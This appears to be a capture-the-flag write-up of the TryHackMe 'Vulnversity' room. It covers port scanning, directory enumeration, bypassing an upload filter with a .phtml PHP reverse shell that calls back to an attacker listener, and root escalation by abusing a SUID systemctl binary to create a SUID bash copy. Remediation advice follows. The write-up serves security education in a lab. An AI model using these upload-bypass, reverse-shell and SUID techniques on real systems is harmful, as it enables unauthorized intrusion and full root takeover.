# Writeup — Vulnversity (File Upload Bypass + SUID PrivEsc)

[![Room](https://img.shields.io/badge/TryHackMe-Vulnversity-blue?style=flat-square)](https://tryhackme.com/room/vulnversity)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green?style=flat-square)](.)
[![Technique](https://img.shields.io/badge/Technique-File_Upload_Bypass-orange?style=flat-square)](.)
[![Result](https://img.shields.io/badge/Result-Root_Shell-success?style=flat-square)](.)

## Overview

> A university web server with a misconfigured file upload feature and a dangerous SUID binary. Classic chain: recon → upload bypass → reverse shell → local privilege escalation.

| Field | Value |
|-------|-------|
| **Target OS** | Ubuntu Linux |
| **Entry Point** | File upload filter bypass (.phtml) |
| **PrivEsc Vector** | SUID `/bin/systemctl` |
| **Result** | Root shell |

---

## Environment

```
Attacker:  Kali Linux
Target:    10.10.x.x (TryHackMe VPN)
```

---

## Phase 1 — Reconnaissance

```bash
nmap -sV -sC -A -p- 10.10.x.x
```

**Key findings:**
```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 3.0.3
22/tcp   open  ssh         OpenSSH 7.2p2
139/tcp  open  netbios-ssn Samba 3.x-4.x
445/tcp  open  netbios-ssn Samba 3.x-4.x
3128/tcp open  http-proxy  Squid http proxy 3.5.12
3333/tcp open  http        Apache httpd 2.4.18
```

**Note:** The web server is on **port 3333**, not the default 80. Always use `-p-` to scan all ports.

---

## Phase 2 — Web Enumeration

```bash
gobuster dir \
  -u http://10.10.x.x:3333 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,html,txt
```

**Output:**
```
/images               (Status: 301)
/css                  (Status: 301)
/js                   (Status: 301)
/fonts                (Status: 301)
/internal             (Status: 301)  ← File upload form found
```

Navigating to `/internal/` reveals a basic file upload form with no visible restrictions.

---

## Phase 3 — File Upload Filter Bypass

**Initial attempt:** Uploading a standard `.php` reverse shell → **blocked** by the server.

**Bypass strategy:** Fuzz alternative PHP extensions that the server may still execute:

Extensions tested: `.php`, `.php3`, `.php4`, `.php5`, `.phtml`, `.pHp`, `.PhP`

```bash
# Using Burp Suite Intruder to fuzz extensions:
# 1. Intercept upload request
# 2. Mark the extension as the payload position
# 3. Load the extension wordlist
# 4. Launch attack — look for 200 response (success)
```

**Result:** `.phtml` extension is **accepted** and executed by Apache as PHP.

### Prepare the Reverse Shell

```bash
# Copy PentestMonkey PHP reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.phtml

# Edit the file: set IP and port
nano shell.phtml
# Change: $ip = '10.x.x.x';  (your TryHackMe VPN IP)
# Change: $port = 4444;
```

### Set Up Listener and Trigger

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — upload shell.phtml via the /internal/ form
# Then navigate to: http://10.10.x.x:3333/internal/uploads/shell.phtml
```

**Shell received:**
```
connect to [10.x.x.x] from (UNKNOWN) [10.10.x.x] 49876
Linux vulnuniversity 4.4.0-142-generic #168-Ubuntu
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Phase 4 — Privilege Escalation (SUID Abuse)

### Find SUID Binaries

```bash
find / -perm -u=s -type f 2>/dev/null
```

**Output (notable):**
```
/usr/bin/newuidmap
/usr/bin/chfn
/usr/bin/passwd
/bin/systemctl      ← Non-standard SUID binary
/usr/bin/sudo
```

`/bin/systemctl` with SUID is a **critical misconfiguration**. `systemctl` runs as root and can be abused to create and start a malicious service unit.

### Exploit systemctl SUID

```bash
# Create a malicious service file that copies bash with SUID
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/bash -c "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
[Install]
WantedBy=multi-user.target' > $TF

# Enable and start the service as root
/bin/systemctl link $TF
/bin/systemctl enable --now $TF

# Execute root shell
/tmp/rootbash -p
```

**Result:**
```
rootbash-4.3# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root)
```

**Root achieved.**

---

## Findings Summary

| # | Finding | Severity |
|---|---------|----------|
| 1 | File upload filter bypass via `.phtml` extension | 🔴 Critical |
| 2 | Uploaded files served from predictable path | 🔴 Critical |
| 3 | `/bin/systemctl` SUID misconfiguration | 🔴 Critical |
| 4 | Apache executes `.phtml` as PHP | 🟠 High |

## Remediation

1. **File Upload:** Whitelist only safe MIME types. Store uploads outside webroot. Never serve them with execute permissions.
2. **SUID:** Remove the SUID bit from `/bin/systemctl` — `chmod u-s /bin/systemctl`
3. **Principle of Least Privilege:** Web server should never run as a user that can call systemctl

---

## Key Takeaways

- Extension blacklists are easy to bypass — always use **whitelists**
- Gobuster is essential: the `/internal/` path wasn't linked from any visible page
- SUID binaries are a top PrivEsc vector — always run `find / -perm -u=s -type f` in post-exploitation
- A GTFOBins lookup on `systemctl` immediately shows the SUID abuse technique

---

🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — TryHackMe controlled environment*
